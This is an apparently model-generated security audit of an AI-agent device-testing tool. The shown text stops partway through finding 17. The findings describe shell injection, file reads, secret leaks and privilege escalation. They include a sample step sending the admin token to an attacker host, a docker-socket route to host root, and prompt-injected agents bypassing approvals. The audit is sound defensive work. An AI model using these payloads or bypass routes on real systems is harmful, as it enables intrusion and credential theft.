# Security audit (INCOMPLETE) — 14 of 14 source units reviewed; 52 findings

- Status: INCOMPLETE — 14 of 14 source units reviewed.
- Findings 52 (critical 0, high 9, medium 24, low 19). Primitives 2. Facts for the owners 8. Refuted and not security 4.
- Commit `4f869b911e1aa9d6e4031ad83485ac52aadddca0`. Model not recorded. Skill `095116d14429`.
- Steps: unit review (14 of 14 units); second check; no pass.
- Not run: cross-unit pass, round 2; lifecycle pass; entry-point pass; variant search; history lens; dependency reachability; dependency parsers; chain step; dependency check.
- Lenses: companion sections in 13 of 14 unit packets; stated invariants: no record.
- Each finding is a source claim of a model; the second check is a model too. Read the code at the cited line before you act.
- For important code, run the audit again into another directory and merge: `final-report.cjs --out <this dir> --also <other dir>`.

## Gaps

- The cross-unit pass did not run.

## Findings

### 1. logcat level goes unquoted into the device shell in Device.logs \(app\_logs is read-only/observe\)

high · confidence high · second check: confirmed · `infinitebuild/device.py:374` · unit review · F-6e080af4b1

- Attacker: A prompt-injected agent, or any caller allowed read-only tools, that controls the \`level\` argument of app\_logs.
- Path: mcp\_server.py:468 app\_logs\(level\) -&gt; mcp\_server.py:471 logs\(package, lines, level\) -&gt; device.py:374 f"logcat ... \*:{level}" -&gt; device.py:375 shell\(cmd\), which the device's sh parses
- Missing control: \`level\` is not checked against V/D/I/W/E/F/S and is not quoted. \`lines\` is cast to int on the same line. app\_logs is in READ\_ONLY \(policy.py:51\), so it needs only 'observe' scope \(policy.py:214\), is not in device\_shell, and is pre-approved.
- Impact: Any device shell command can run through a tool that is classed as read-only. This gets around the locked profile's device\_shell deny and the Claude Code approval for shell, and it gives observe-scoped callers a device shell that otherwise needs admin.
- Fix: Check that level matches \[VDIWEFS\] \(for example, raise ValueError when \`level.upper\(\) not in 'VDIWEFS'\` or its length is not 1\) before the command is built.
- Second check: confirmed. \`level\` is put unquoted into \`logcat ... \*:{level}\` and run through the device shell. app\_logs is in READ\_ONLY, so it needs only 'observe' and is pre-approved, which takes the lowest scope straight to an admin-only capability. (`infinitebuild/device.py:368-375; infinitebuild/mcp_server.py:467-471; infinitebuild/policy.py:50-51,214-215`) Gain: Arbitrary device shell commands from an observe-scope token, or from a locked or pre-approved agent.. Blast radius: own.

### 2. Ticket steps given as a file path read any host file, so a control token can read the admin server token

high · confidence high · second check: confirmed · `infinitebuild/loop.py:271` · unit review · F-55922fee67

- Attacker: A REST caller with a control-scope token \(or an observe+control pair\). They control the \`steps\` field of POST /api/v1/tickets/{id}/look.
- Path: server.py:423 passes body\['steps'\] to loop.look -&gt; loop.py:493 \_steps\(steps\) -&gt; loop.py:271-274: a short string with no newline that names an existing path is opened with Path\(s\).expanduser\(\) and yaml.safe\_load, and a scalar or list is returned as the steps -&gt; loop.py:580 t\['steps'\]=steps, then save\(\) at loop.py:536 writes ticket.json -&gt; server.py:407 GET /api/v1/tickets/{id} \(observe scope\) returns the whole ticket, including steps.
- Missing control: Nothing limits the step-file path to the project's tests folder or to INFINITEBUILD\_PROJECTS. policy.denied only path-checks the keys project/project\_dir/path/tests/folder \(policy.py:370\), never \`steps\`.
- Impact: The caller can read any host file that parses as a YAML string or list. This includes \~/.infinitebuild/server\_token, the legacy token that tokens.check \(tokens.py:101-102\) treats as admin, so control escalates to admin. It also includes files such as \~/.git-credentials and private keys. The same path gets past a policy \`projects:\` restriction for MCP agents.
- Fix: Accept only inline steps from REST/MCP callers. If a path must be accepted, resolve it and require it to be inside the ticket's project tests folder, then reject a result that is not a list of steps.
- Second check: confirmed. \_steps opens any existing path given as a short string with Path.expanduser and yaml.safe\_load, and returns a scalar or list as-is. look stores it in t\['steps'\] and saves it. policy.denied never path-checks \`steps\`. The server token file holds a plain token\_urlsafe string, which YAML loads as a string. (`infinitebuild/loop.py:265-276, 494, 531, 536; infinitebuild/server.py:48-61, 405-426; infinitebuild/tokens.py:101-102; infinitebuild/policy.py:369-377`) Gain: Reads any host file that parses as YAML into a string or list, including \~/.infinitebuild/server\_token \(the legacy token, which tokens.check treats as admin\). The content is stored in ticket.json steps and returned by GET /api/v1/tickets/{id}. This escalates control to admin and also exposes other host files.. Blast radius: other-users.

### 3. remote\_control\_link hands a control-scope caller a full-dashboard credential that includes admin powers, approvals and unfreeze

high · confidence high · second check: confirmed · `infinitebuild/mcp_server.py:887` · unit review · F-e50672c1b9

- Attacker: A remote MCP-over-HTTP client holding only a 'control'-scope token \(serve\_http\), or a prompt-injected agent when INFINITEBUILD\_USERS logins protect the dashboard.
- Path: tools/call remote\_control\_link\(public=True\) -&gt; \_scope\_gate needs tool\_scope\('remote\_control\_link'\) which is 'control' because it is not in READ\_ONLY, GROUPS or BUILDS \(policy.py:44,212-222\) -&gt; mcp\_server.py:894 create\_control\(\) checks only allowed\('outbound'\) \(share.py:115\), not the caller's scope, then returns a /c/&lt;token&gt; link through a Cloudflare tunnel -&gt; dashboard.py:360-372 sets the ib\_ctl cookie -&gt; dashboard.py:65-71 auth lets every route through, including /api/approvals/{id}/approve \(575\), /api/unfreeze \(567\), /api/update \(203\), /api/install \(141\), /api/flows/{id} with unredacted bodies \(519\) and /api/action \(449\).
- Missing control: Nothing requires the admin scope or a human approval before the tool mints a credential that is stronger than admin. The tool is also not in the outbound group, so the outbound budget and require\_approval: \[outbound\] do not apply. Its weaker sibling share\_link \(view-only\) is outbound and therefore needs admin.
- Impact: A control-scope token holder gets admin-level actions \(installs, update/rollback with process restart, device shell through the dashboard\), unredacted captured traffic, and the power to approve its own pending approvals and lift the kill switch, which the threat model says only a person can do.
- Fix: Have tool\_scope return 'admin' for remote\_control\_link \(or add it to the outbound group for public=True and require admin for any form\), and have create\_control refuse when policy.CALLER\_SCOPE or the HTTP token scope is below admin.
- Second check: confirmed. remote\_control\_link is in no group and not in READ\_ONLY, so tool\_scope gives 'control'. create\_control checks only allowed\('outbound'\), never the caller's scope. A valid ib\_ctl cookie passes the dashboard auth middleware for every route. (`infinitebuild/mcp_server.py:886-900; infinitebuild/share.py:111-131; infinitebuild/policy.py:42-49,212-222; infinitebuild/dashboard.py:60-71, 360-372`) Gain: A /c/&lt;token&gt; link, through a Cloudflare tunnel, that unlocks every dashboard route: approvals, unfreeze, update/rollback with a restart, install, unredacted flows, and device actions including the shell through url/SETTINGS. In effect it is more than admin.. Blast radius: other-users.

### 4. Control-scope REST steps expand ${env.\*}, exposing the server token and other process secrets

high · confidence high · second check: confirmed · `infinitebuild/server.py:423` · unit review · F-a8c02fb4a4

- Attacker: Holder of a control-scope API token \(or a leaked CI token\), who controls the JSON \`steps\` of POST /api/v1/tickets/{id}/look.
- Path: POST /api/v1/tickets/{id}/look body.steps \(server.py:409-423, needs only 'control' per tokens.py:128\) -&gt; loop.look -&gt; loop.capture runs run\_step\(dev, resolve\_secrets\(step\)\) \(loop.py:341\) -&gt; accounts.resolve replaces ${env.NAME} with os.environ\[NAME\] for any name \(accounts.py:152-155\) -&gt; testrunner.run\_step sends it to goto/type/shell/tap \(testrunner.py:107-108, 123-124, 150-151\). testrunner.run\_on\_device:282 does the same for test files that the \`tests\` parameter points to.
- Missing control: Steps from a REST caller or an agent reach a resolver made for the operator's own test files. That resolver expands any process environment variable, and nothing restricts this to an allow-list. mask\(\) \(accounts.py:168\) hides only account values, so env values also appear unmasked in error text.
- Impact: A step like {goto: "https:​//attacker/?t=${env.INFINITEBUILD\_SERVER\_TOKEN}"} on a web device sends the legacy admin token, the webhook secret or cloud keys to the attacker. That turns a control token into admin, and the DLP check only ever sees the placeholder.
- Fix: Do not expand ${env.\*} in steps that come from REST, MCP or tickets \(or allow only names listed in an explicit allow-list\), and pass untrusted steps through a resolver that handles ${account.\*} only.
- Second check: confirmed. capture\(\) runs run\_step\(dev, resolve\_secrets\(step\)\). accounts.resolve replaces ${env.NAME} with os.environ\[NAME\] for any name, and mask\(\) redacts only account values. (`infinitebuild/loop.py:341,346; infinitebuild/accounts.py:144-174; infinitebuild/testrunner.py:107-108; deploy/docker-compose.yml:18`) Gain: Any process env variable, including INFINITEBUILD\_SERVER\_TOKEN \(admin, set as an env var in the shipped compose file\). It is expanded into steps and can leave through \`goto\` on a web device or appear unmasked in step error text stored in the ticket.. Blast radius: other-users.

### 5. Shipped server compose puts the autopilot agent and its builds next to the host Docker socket and host network, so the agent can read the scrubbed server secret

high · conditional · confidence medium · second check: confirmed · `deploy/docker-compose.yml:14` · unit review · F-2b0dd47f3f

- **Holds if:** The configured autopilot agent may run shell commands or trigger a build of the code it edits \(the normal autopilot loop\), and the active policy profile is not \`locked\`.
- Attacker: The autopilot agent itself, or a party that steers it through prompt injection \(text in a labelled or trusted GitHub issue body, or screen text, logs or API bodies from the app under test\). Both are listed as attackers in the threat model.
- Path: Issue text or app content -&gt; server.py:514 opens a ticket and server.py:271-280 starts the INFINITEBUILD\_AUTOPILOT agent inside the same container \(env scrubbed by scrub\_env at server.py:235-246\) -&gt; the agent runs shell commands, or edits the build files of its worktree and calls ticket\_check build=true, which runs that build in the container -&gt; the container has /var/run/docker.sock \(docker-compose.yml:14\), the docker CLI \(Dockerfile:10\) and network\_mode: host \(docker-compose.yml:12\) -&gt; \`docker inspect\` on the infinitebuild container prints Config.Env, including INFINITEBUILD\_SERVER\_TOKEN and INFINITEBUILD\_WEBHOOK\_SECRET \(set at docker-compose.yml:18,21\), and \`docker run --privileged -v /:/host\` gives root on the host. Inferred step: the agent can run a shell command or a build of code it wrote, which the documented loop needs \(SERVER.md:120-121, autopilot prompt steps 4-5\).
- Missing control: The deployment gives every process in the server container, including the autopilot agent and project builds, the Docker socket and the host network namespace. Nothing isolates the agent from the daemon socket, so the 'secrets removed from its environment' defence can be undone by reading the container's configuration from the daemon.
- Impact: Root on the Docker host, the server's admin API token and webhook secret \(so it can forge webhooks and drive the fleet\), and access to host-loopback and internal-network services through the host network. This breaks the threat-model row 'The autopilot agent itself \| Reads the server's secrets from its environment'.
- Fix: Do not run the autopilot agent or project builds in the container that holds docker.sock. Run them in a separate container or as a separate user with no socket, no host network and no server env, or put a Docker socket proxy in front of the daemon that allows only the container operations the redroid backend uses \(create/start/stop/rm/pause/commit for infinitebuild-\* names\) and denies inspect of the server container and privileged runs that bind-mount the host.
- Second check: confirmed. The shipped compose file mounts /var/run/docker.sock with network\_mode host, the image installs docker.io, and the autopilot is started as a subprocess in the same container. scrub\_env only removes variables from the child's environment, and the daemon still reports them. (`deploy/docker-compose.yml:12-21; Dockerfile:10; infinitebuild/server.py:231-246, 271-280`) Gain: Through the mounted Docker socket and the docker CLI: \`docker inspect\` reveals INFINITEBUILD\_SERVER\_TOKEN and INFINITEBUILD\_WEBHOOK\_SECRET, and a privileged container gives root on the Docker host. network\_mode: host also exposes host-loopback services.. Blast radius: other-users.

### 6. Test-step expansion \`${env.NAME}\` exposes any environment variable of the InfiniteBuild process to agents and token holders

high · conditional · confidence medium · second check: confirmed · `infinitebuild/accounts.py:152` · unit review · F-aac74e13db

- **Holds if:** The process that runs the steps \(the MCP server over stdio or HTTP, or \`infinitebuild serve\`\) has secrets in its environment, which the threat model's autopilot-scrubbing defence implies.
- Attacker: A prompt-injected agent \(stdio MCP\) or a REST/MCP-over-HTTP caller with a 'control' token. Either one supplies step text to \`do\_steps\` or writes a test file \(for example with save\_flow or ticket steps\). The app under test can also plant \`${env.X}\` as a UI label that heal later writes into a test file.
- Path: do\_steps\(steps\) agent.py:679-698 writes the steps to a YAML spec -&gt; testrunner.run\_on\_device calls resolve\_secrets\(step\) on every step \(testrunner.py:282, scenarios at 473\) -&gt; accounts.resolve substitutes os.environ\[NAME\] for any NAME \(accounts.py:152-155\) -&gt; the step runs, e.g. \`goto: http:​//x/?k=${env.GITHUB\_TOKEN}\` \(testrunner.py:108\). The web device writes the request URL to flows.jsonl \(web.py:60-74\), which the read-only api\_calls tool returns. Alternatively \`type:\` the value into a field and read it back with snapshot \(snap.py:67, no masking\), or fail a \`tap:\` so the error carries the value. mask\(\) redacts only account values \(accounts.py:139-141,168-174\), not env values. Inferred step: the error text of device.wait\_for includes the query.
- Missing control: resolve\(\) has no allow-list of the env names a test may read, and the expanded env values are never added to the set that mask\(\)/DLP redact. do\_steps is in no policy group, so it is allowed with a 'control' token and in the 'safe' and 'locked' profiles.
- Impact: An agent or a control-scope token reads every secret in the environment of the MCP or server process. Examples are cloud keys, GitHub tokens, API keys, and INFINITEBUILD\_\* settings. A \`goto\` on a web device sends them off the machine outside the outbound group and DLP. This defeats the threat-model defences that keep secrets out of the agent's reach and that claim Claude never sees secret values.
- Fix: Expand \`${env.NAME}\` only for names in an operator-set allow-list, or only for names with a fixed prefix such as INFINITEBUILD\_TEST\_\*. Add every expanded value to secrets\(\) so that mask\(\) and dlp.scan redact it.
- Second check: confirmed. do\_steps writes the steps to a spec and run\_test runs it. run\_on\_device calls resolve\_secrets on each step, which expands ${env.ANY}, and the errors are only masked for account values. This overlaps with F-a8c02fb4a4 but also covers the MCP do\_steps path. (`infinitebuild/agent.py:679-704; infinitebuild/testrunner.py:280-285; infinitebuild/accounts.py:144-174`) Gain: The value of any env variable of the MCP or server process. It is exposed through the step error text \(mask\(\) covers only account values\) or sent off the machine through \`goto\` on a web device, skipping the outbound group and DLP.. Blast radius: other-users.

### 7. Control-scope token can start the autopilot agent with its own ticket text

high · conditional · confidence medium · second check: confirmed · `infinitebuild/server.py:395` · unit review · F-9b0fedd95f

- **Holds if:** The command in INFINITEBUILD\_AUTOPILOT lets the agent run tools \(builds, shell, git push\) without asking a person each time.
- Attacker: Holder of a control-scope token who POSTs {"text": ..., "autopilot": true} to /api/v1/tickets.
- Path: tokens.route\_scope gives POST /api/v1/tickets 'control' \(tokens.py:122-128\) -&gt; tickets\(\) calls autopilot\(t, ...\) when body.autopilot is true \(server.py:395-396\) -&gt; autopilot only checks policy allowed\('autopilot'\) \(server.py:252-254\) -&gt; Popen of the configured agent command with the caller's text in the prompt \(server.py:271-280\); the agent's local MCP connection has no token scope. Inferred step: the configured agent runs builds, shell and git/PR tools without a human approving each one, as unattended autopilot requires.
- Missing control: Starting autopilot is not checked against the admin scope, though it leads to host builds, commits and outbound PRs, all of which are admin-only actions.
- Impact: A control token becomes an unattended agent on the host, running whatever the token holder writes as the ticket. The fence is only text in the prompt, and the token holder writes both the ticket and the request.
- Fix: Require admin scope when body.autopilot is set \(or never start autopilot from REST\), for example by having route\_scope or tickets\(\) check the body.
- Second check: confirmed. tickets\(\) calls autopilot\(\) whenever body.autopilot is true \(server.py:395-396\). autopilot\(\) only checks policy allowed\('autopilot'\) \(server.py:252-254\), not the caller's scope. route\_scope gives POST /api/v1/tickets 'control' \(tokens.py:122-128\). An unattended autopilot command is the documented use, so the condition is plausible. (`infinitebuild/server.py:395-396, 249-285; infinitebuild/tokens.py:122-128; infinitebuild/policy.py:212-222`) Gain: It starts the configured agent process on the host \(server.py:280\). That agent works in the project worktree with the caller's ticket text in its prompt. Its local MCP connection has no token scope, so it can run admin-only actions: host builds \(ticket\_check build=true\), host tools, commits and PRs. The only fence is prompt text.. Blast radius: other-users.

### 8. Headless Chromium opens an unauthenticated DevTools \(CDP\) port on fixed 127.0.0.1:9222 that emulated/simulated apps under test can reach

high · confidence medium · second check: confirmed · `infinitebuild/web.py:282` · unit review · F-dc06564b8a

- Attacker: The app under test running on an Android emulator \(reaches host loopback via 10.0.2.2\) or an iOS simulator \(shares host network\), or another local account on a shared Linux server; it controls raw TCP/WebSocket traffic to 127.0.0.1:9222.
- Path: WebFleet.\_ensure launches Chromium with --remote-debugging-port=9222 \(web.py:279-282\) whenever a web device is started \(fleet\_up, mcp\_server.py:169 -&gt; web.py:285\) -&gt; Chrome listens on host loopback with no token -&gt; a native client sends GET /json/version with Host '10.0.2.2:9222' or '127.0.0.1:9222' and opens the browser WebSocket with no Origin header \(inferred step: Chrome's Host check accepts IP literals and --remote-allow-origins applies only when an Origin is sent\) -&gt; full CDP control of the browser.
- Missing control: Nothing authenticates the CDP endpoint and it is opened by default; the code's own screencast uses context.new\_cdp\_session \(stream.py:184\), so the TCP port is not needed for streaming.
- Impact: The attacker can read cookies and storage of every web device \(test-account sessions\), navigate pages to file:​// and read host files with Runtime.evaluate, and use Browser.setDownloadBehavior to write files anywhere the user can write, which leads to code execution on the developer machine. Policy, audit and rate limits are all bypassed.
- Fix: Do not pass --remote-debugging-port by default and let Playwright use its pipe transport. If a DevTools endpoint is needed for devtools\_info, make it opt-in, put it on a random port, and say clearly that any local process or emulator can drive it.
- Second check: confirmed. WebFleet.\_ensure always launches Chromium with --remote-debugging-port on a fixed default port and no auth \(web.py:279-282\). Chrome binds it to host loopback, which emulator apps reach through 10.0.2.2 and simulator apps reach directly. Whether Chrome accepts the connection depends on its Host/Origin checks, which are outside this repository. (`infinitebuild/web.py:274-282; infinitebuild/mcp_server.py:168-169`) Gain: Full Chrome DevTools Protocol control of the shared headless browser that hosts every web device: cookies and storage of test sessions, navigation to file:​// URLs to read host files, and download-behaviour file writes on the host. Policy and audit are bypassed.. Blast radius: other-users.

### 9. Web device navigation accepts file:​// and other non-web schemes, so a control-scoped caller can read host files

high (reported medium) · confidence medium · second check: confirmed · `infinitebuild/web.py:145` · unit review · F-9e6114e799

- Attacker: A REST caller with a control-scoped token, or a prompt-injected agent under the safe/locked profile; it controls the \`url\` argument of fleet\_up, or a \`goto\`/\`launch\` step.
- Path: fleet\_up\(url\) is a 'control' tool \(mcp\_server.py:155, policy.py:212-222 gives it no host/outbound group\) -&gt; WEB\_FLEET.up\(..., url\) \(mcp\_server.py:169\) -&gt; WebDevice.goto\(url\) \(web.py:299 -&gt; web.py:145\) runs page.goto with any scheme; launch only checks for '://' \(web.py:148\) -&gt; screenshot / ui\_tree \(observe scope, mcp\_server.py:218\) returns the rendered file or directory listing. Inferred step: the REST server exposes these MCP tools to scoped tokens through CALLER\_SCOPE.
- Missing control: goto/launch have no allow-list of http/https \(and about:blank\). The policy \`projects\` folder limit \(policy.py:369-377\) and the locked profile's host-command block do not cover file:​// URLs.
- Impact: The caller can read arbitrary files that the InfiniteBuild user can read \(SSH keys, .env files, other projects\) and directory listings outside the allowed project folders, without the admin scope or the host group that the policy requires for host access.
- Fix: In WebDevice.goto, refuse any URL whose scheme is not http or https \(keep about:blank for stop\_app\), and apply the same check to the url argument of fleet\_up.
- Second check: confirmed. There is no scheme allow-list anywhere on the goto path, and the policy projects check never inspects \`url\`. (`infinitebuild/web.py:144-151, 284-300; infinitebuild/mcp_server.py:154-170, 307-317; infinitebuild/policy.py:212-222`) Gain: fleet\_up\(url='file:​///home/u/.infinitebuild/server\_token'\) or open\_url\(file:​//...\) \(both control scope\) reach WebDevice.goto, which calls page.goto with any scheme \(web.py:144-145\). The \_route mock handler does not filter schemes \(web.py:76-91\). ui\_tree or screenshot \(observe scope\) then returns the file text or a directory listing. That is an arbitrary file read as the user, including the admin server token, which escalates control to admin.. Blast radius: other-users.

### 10. Dashboard local mode trusts every loopback client, including apps inside AVD emulators \(10.0.2.2\) and iOS simulators

medium (reported high) · confidence high · second check: confirmed · `infinitebuild/dashboard.py:30` · unit review · F-4fc3231f05

- Attacker: The app under test running in an Android emulator or iOS simulator. It opens a raw HTTP connection to 10.0.2.2:8787 \(or 127.0.0.1:8787 on iOS\) and sets Host: localhost:8787 itself, and Origin: http:​//localhost:8787 where a check needs it.
- Path: Emulator 10.0.2.2 maps to host loopback, as the code itself notes at dashboard.py:676-677 -&gt; check\_request accepts it because the Host is in the allowlist and a non-browser sends no Origin/Sec-Fetch-Site \(websec.py:47-56\) -&gt; auth\(\) calls \_user\(\), which returns 'local' whenever USERS is empty \(dashboard.py:29-31, 70\) -&gt; every route answers: /api/action \(453\), /api/install \(161, include\_real=True\), /api/flows and /api/flows/{id} \(510-521\), /api/unfreeze and /api/approvals \(563-576, where \_from\_browser only compares the forged Origin with the forged Host\), /api/update \(203\).
- Missing control: Local mode has no per-session secret or token. The defence rests on headers that only a browser fills in honestly, but less-trusted code under test on the same host \(emulators, simulators\) can reach the loopback listener.
- Impact: Code under test can drive every device, including real phones, install APKs, read captured API traffic of all devices \(tokens and personal test data\), approve the agent's pending risky actions and release the kill switch. This breaks the threat model's 'app under test' and 'kill switch only a person can release' defences.
- Fix: In local mode, require a random per-launch secret \(set as a SameSite=Strict cookie when the dashboard is opened via a URL that carries the secret, or a header\) on every route. Refuse requests whose peer address is not the local user's own loopback, and do not treat Origin as proof of a person for unfreeze/approvals.
- Second check: confirmed. In local mode \_user\(\) returns 'local' for every request. check\_request trusts the Host header and only rejects an Origin that is present and mismatched. \_from\_browser only compares Origin with Host, and the client controls both. The emulator reaches host loopback through 10.0.2.2, as the code itself notes. The precondition is malicious code inside an emulator, and for iOS the gain is nothing, so the severity is medium rather than high. (`infinitebuild/dashboard.py:29-31, 70, 549-576, 663, 676-677; infinitebuild/websec.py:45-61`) Gain: Android: full dashboard control. It can drive every device including real ones \(/api/action, include\_real=True\), install packages \(/api/install\), read every device's captured traffic \(/api/flows, /api/flows/{id}\), approve pending agent actions and lift the kill switch. A non-browser client sets Host: localhost and sends no Origin, or a matching forged Origin. The iOS case adds nothing.. Blast radius: other-users.

### 11. Shell injection into the device shell through the 'url' action

medium · confidence high · second check: confirmed · `infinitebuild/dashboard.py:478` · unit review · F-4b3c4ab722

- Attacker: A dashboard user on a shared server, a holder of a control link opened through a tunnel, or the app under test via the local-mode issue. They control a\['url'\] in POST /api/action.
- Path: POST /api/action body \(dashboard.py:450\) -&gt; do\(\) type 'url' for a non-web device \(474-478\) -&gt; f"am start ... -d '{a\['url'\]}'" -&gt; Device.shell passes the string to \`adb shell\` as one command line \(device.py:103-104\) -&gt; a ' in the URL ends the quote and runs any command on the device. The device list includes real devices \(453\).
- Missing control: The URL is not quoted with shlex.quote before it goes into the shell string, and its form is not validated.
- Impact: Arbitrary device-shell commands on any emulator or real phone. The dashboard offers no shell otherwise, and the policy treats device shell as a separate group. On redroid, the shell is in a --privileged container \(backends.py:102\), so root there reaches the host.
- Fix: Use shlex.quote\(a\['url'\]\) \(or pass am arguments without a shell\), and accept only URL schemes that parse.
- Second check: confirmed. The URL is placed in single quotes with no escaping: f"am start ... -d '{a\['url'\]}'". Device.shell passes it to \`adb shell\` as one command line. A quote in the URL breaks out. The sibling MCP open\_url uses shlex.quote \(mcp\_server.py:316\). (`infinitebuild/dashboard.py:474-478; infinitebuild/device.py:103-104`) Gain: Arbitrary adb shell commands \(shell uid, or root on rooted emulators/redroid\) on any listed device, including real phones.. Blast radius: other-users.

### 12. Recorded-test name allows writing .yaml files anywhere \(path traversal\)

medium · confidence high · second check: confirmed · `infinitebuild/dashboard.py:502` · unit review · F-a7afb5808a

- Attacker: A dashboard user, a control-link holder, or the app under test via the local-mode issue. They control 'name' in POST /api/record/stop and step contents via /api/action.
- Path: POST /api/record/stop JSON name \(dashboard.py:498\) -&gt; Path\('tests'\) / f'{name}.yaml' with '../' or an absolute name \(502\) -&gt; path.write\_text\(yaml\) \(505\).
- Missing control: There is no check that the name is a plain file name, or that the resolved path stays under ./tests.
- Impact: Creates or overwrites any file ending in .yaml that the host user can write, outside InfiniteBuild's folders, with partly attacker-chosen content. Examples are project config or CI files, or other tests.
- Fix: Require name to match \[A-Za-z0-9.\_-\]{1,80} \(no leading dot\), or check that the resolved path is inside the resolved tests folder.
- Second check: confirmed. path = Path\('tests'\) / f'{name}.yaml' with no check on name. An absolute name replaces the base and '../' escapes it, and then path.write\_text runs. (`infinitebuild/dashboard.py:498-505`) Gain: They can create or overwrite any file ending in .yaml that the host user can write, using '../' or an absolute name. The content is a fixed-shape YAML document \(name plus recorded steps\), so it is mostly not chosen by the attacker.. Blast radius: other-users.

### 13. Unauthenticated /login request body can be up to 1 GiB and is buffered in memory

medium (reported low) · confidence high · second check: confirmed · `infinitebuild/dashboard.py:580` · unit review · F-214a9ea4de

- Attacker: A host on the LAN that can reach a team dashboard listening on 0.0.0.0 \(USERS set\). This is unauthenticated.
- Path: POST /login is allowed before authentication \(dashboard.py:70\) -&gt; await req.post\(\) \(81\) reads the whole body into memory, with client\_max\_size=1 GiB set for the whole app \(580\).
- Missing control: There is no small body limit on /login or other pre-auth routes. The 1 GiB limit exists for APK upload but applies to every route.
- Impact: A few parallel requests can exhaust memory and stop the dashboard for all users.
- Fix: Use a small default client\_max\_size and stream large uploads only in install\_api \(it already uses multipart reading\), or check Content-Length on /login.
- Second check: confirmed. The auth middleware lets /login through before authentication. The login handler calls \`await req.post\(\)\` with the app-wide client\_max\_size=1024\*\*3, and no route sets a smaller limit. (`infinitebuild/dashboard.py:70, 79-81, 580, 663`) Gain: Each POST /login is read fully into memory up to 1 GiB, and aiohttp's read\(\) then copies it to bytes, so the peak is about 2 GiB per request. The throttle only counts failures after the body has been read. A few parallel requests can exhaust memory and stop the dashboard and fleet control for every user.. Blast radius: other-users.

### 14. Unknown key names go unquoted into the device shell in Device.key \(press\_key gets around the device\_shell policy and approval\)

medium (reported high) · confidence high · second check: confirmed · `infinitebuild/device.py:196` · unit review · F-d5970651d8

- Attacker: A prompt-injected or rogue agent \(or a YAML test or do\_steps step it writes\) that controls the \`key\` argument of press\_key.
- Path: mcp\_server.py:300 press\_key\(key\) -&gt; mcp\_server.py:304 d.key\(key\) -&gt; device.py:195 KEYCODES.get\(..., key\) returns the raw string when the name is unknown -&gt; device.py:196 shell\(f"input keyevent {code}"\) -&gt; device.py:101 adb shell, which the device's sh parses
- Missing control: Nothing checks that the key is a known name or an integer before it goes into the shell string. A value like \`ENTER; &lt;cmd&gt;\` runs &lt;cmd&gt; as a device shell command. press\_key is not in the device\_shell group \(policy.py:48\), so neither the locked profile's deny nor the Claude Code approval prompt applies to it \(claude\_code.py:52-54 pre-approves it\).
- Impact: The agent runs any shell command on the emulator without the approval and policy that the \`shell\` tool needs. On rooted images that can include reading app data or captured tokens, and reaching internal networks from the device.
- Fix: Accept only KEYCODES names or a value that int\(\) accepts, raise an error for anything else, and send str\(int\(code\)\) to the shell.
- Second check: confirmed. For an unknown key name, KEYCODES.get returns the raw string, which is put unquoted into \`input keyevent {code}\` and run by the device sh through adb shell. press\_key is not in any group, so tool\_scope gives 'control' and the standard tier pre-approves it. (`infinitebuild/device.py:194-196; infinitebuild/mcp_server.py:299-304; infinitebuild/policy.py:48,212-222; infinitebuild/claude_code.py:52-54`) Gain: Arbitrary device shell commands \(shell uid, and root on rooted emulators\) that skip the device\_shell scope/policy and the Claude Code approval prompt.. Blast radius: own.

### 15. Package name goes unquoted into \`pm path\` in devloop.smart\_install and app\_update

medium (reported high) · confidence high · second check: confirmed · `infinitebuild/devloop.py:278` · unit review · F-0d58b7924d

- Attacker: A prompt-injected agent that controls the \`package\` argument of install\_apk. A second source is a project whose app.json gives an arbitrary android.package.
- Path: mcp\_server.py:367 install\_apk\(path, devices, package\) -&gt; mcp\_server.py:374 smart\_install\(path, devs, package\) -&gt; devloop.py:278 d.shell\(f"pm path {package}"\). Also devloop.py:70 reads app.json android.package with no format check -&gt; devloop.py:315 d.shell\(f"pm path {info\['package'\]}"\)
- Missing control: The package name is not quoted and is not checked against Android's package-name format. install\_apk is a pre-approved 'control' tool and is not in the host or device\_shell groups.
- Impact: Any device shell command runs on every selected emulator without the device\_shell policy or approval.
- Fix: Use shlex.quote\(package\) at lines 278 and 315, and require re.fullmatch\(r"\[A-Za-z\]\[\\w\]\*\(\\.\[A-Za-z\]\[\\w\]\*\)+", package\) in smart\_install and detect\(\).
- Second check: confirmed. smart\_install runs d.shell\(f"pm path {package}"\) with no quoting or format check, and install\_apk is a control-scope, pre-approved tool. The app.json variant adds nothing, because app\_update already runs the project's own build. (`infinitebuild/devloop.py:277-278, 67-71, 314-315; infinitebuild/mcp_server.py:366-374`) Gain: install\_apk path: arbitrary device shell commands on every selected device, skipping the device\_shell scope, policy and approval. app.json path: nothing beyond the build code the author already controls.. Blast radius: own.

### 16. build-image clones third-party redroid-script at an unpinned HEAD and runs it \(and its requirements\) without integrity checks

medium · confidence high · second check: confirmed · `infinitebuild/images.py:177` · unit review · F-a74c57e243

- Attacker: Whoever controls or compromises github.com/ayasa520/redroid-script or the PyPI packages it lists.
- Path: images.py:175 git pull --ff-only / images.py:177 git clone --depth 1 SCRIPT\_REPO \(no commit pin\) -&gt; images.py:179 pip install --break-system-packages -r requirements.txt -&gt; images.py:187 python3 redroid.py
- Missing control: No commit SHA pin or hash check before code from a third-party repository is installed and run on the host. The project pins and verifies its own releases and Actions but does not pin this.
- Impact: A change upstream runs with the user's permissions on the developer machine the next time build-image runs.
- Fix: Check out a fixed, reviewed commit SHA \(git fetch &lt;sha&gt; &amp;&amp; git checkout &lt;sha&gt;\) and install its requirements with --require-hashes, or vendor the script.
- Second check: confirmed. The code runs git clone --depth 1 / git pull --ff-only of SCRIPT\_REPO with no SHA pin, then pip install -r requirements.txt and python3 redroid.py, with no integrity check. (`infinitebuild/images.py:174-187`) Gain: Code execution as the host user \(with docker access\) the next time the operator runs build-image. Neither the commit nor the requirements are pinned.. Blast radius: other-users.

### 17. Ticket look/check run \`shell\` steps for control-scope callers and under the locked profile, getting past the device\_shell scope and policy

medium (reported high) · confidence high · second check: confirmed · `infinitebuild/loop.py:341` · unit review · F-947fbba0ad

- Attacker: A REST caller with a control-scope token, or a prompt-injected agent under the \`safe\`/\`locked\` profile. They control the \`steps\` list of ticket\_look.
- Path: server.py:416 policy.denied\('ticket\_look', body\) -&gt; policy.py:212-222 tool\_scope gives 'control' \(ticket\_look is in BUILDS with build=False, not in the device\_shell group\) -&gt; server.py:423 loop.look\(steps\) -&gt; loop.py:501 spec -&gt; loop.py:341 run\_step\(dev, step\) -&gt; testrunner.py:150-151 \`shell\` -&gt; dev.shell\(arg\). The steps are also stored and re-run by check \(loop.py:641\) and shrink.
